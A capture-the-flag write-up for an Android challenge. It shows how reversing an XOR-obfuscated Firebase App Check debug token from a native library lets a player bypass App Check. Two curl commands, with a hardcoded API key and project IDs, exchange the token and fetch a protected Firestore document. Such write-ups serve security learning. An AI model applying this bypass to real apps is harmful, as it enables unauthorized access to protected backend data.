# The Vault – Writeup

**Category:** Android / Firebase Firestore  
**Difficulty:** Medium

---

## Challenge Overview

Decompiling the APK reveals that `verifyFlag3()` directly queries a Firestore document.

```java
FirebaseFirestore
    .getInstance()
    .collection("flags")
    .document("flag3")
    .get();
```

From this, the target document can be identified as:

```text
Collection : flags
Document   : flag3
```

---

## Challenge Hint

The hint states:

> "The token is hiding in plain sight."

Reviewing the application startup sequence shows that Firebase App Check is initialized before the Firestore request.

The application uses a custom **Debug App Check Provider**, with the debug token generated from native code.

---

## Native Analysis

Inside `libfam.so`, the function `getDebugToken()` stores an obfuscated value.

Reversing the XOR routine reveals the App Check debug token:

```text
8F76557D-A35A-4B51-94D4-D0DF98D79B55
```

---

## Step 1 – Exchange the Debug Token

Exchange the recovered debug token for a valid Firebase App Check token.

```bash
curl -s -X POST \
'https://firebaseappcheck.googleapis.com/v1/projects/674578159678/apps/1:674578159678:android:775058d15777caf841996f:exchangeDebugToken' \
-H 'Content-Type: application/json' \
-H 'X-Goog-Api-Key: AIzaSyAes0IV3Hq3pN0oYmZJ1kfKl9vcvQEF2ww' \
--data '{"debug_token":"8F76557D-A35A-4B51-94D4-D0DF98D79B55"}'
```

Store the returned App Check token.

---

## Step 2 – Query Firestore

Using the App Check token, request the Firestore document directly.

```bash
curl -s \
'https://firestore.googleapis.com/v1/projects/fam-ctf/databases/(default)/documents/flags/flag3?key=AIzaSyAes0IV3Hq3pN0oYmZJ1kfKl9vcvQEF2ww' \
-H 'X-Firebase-AppCheck: <APP_CHECK_TOKEN>'
```

The server returns:

```json
{
  "fields": {
    "value": {
      "stringValue": "FAM{4pp_ch3ck_byp4ss_g00d_j0b}"
    }
  }
}
```

---

# Flag

```text
FAM{4pp_ch3ck_byp4ss_g00d_j0b}
```
